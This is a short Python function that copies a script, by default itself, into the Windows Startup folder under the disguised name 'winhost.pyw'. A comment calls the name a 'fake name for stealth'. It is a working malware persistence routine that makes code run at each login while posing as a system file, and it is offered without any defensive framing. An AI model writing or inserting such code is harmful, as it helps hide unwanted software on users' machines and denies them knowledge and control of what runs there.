import os
import shutil

def add_to_startup(file_path=None):
    # Default to this script if no file_path is provided
    if file_path is None:
        file_path = os.path.abspath(__file__)

    # Startup folder path
    startup_dir = os.path.join(os.getenv("APPDATA"), "Microsoft\\Windows\\Start Menu\\Programs\\Startup")
    target_path = os.path.join(startup_dir, "winhost.pyw")  # Fake name for stealth

    # Copy to startup
    if not os.path.exists(target_path):
        shutil.copyfile(file_path, target_path)
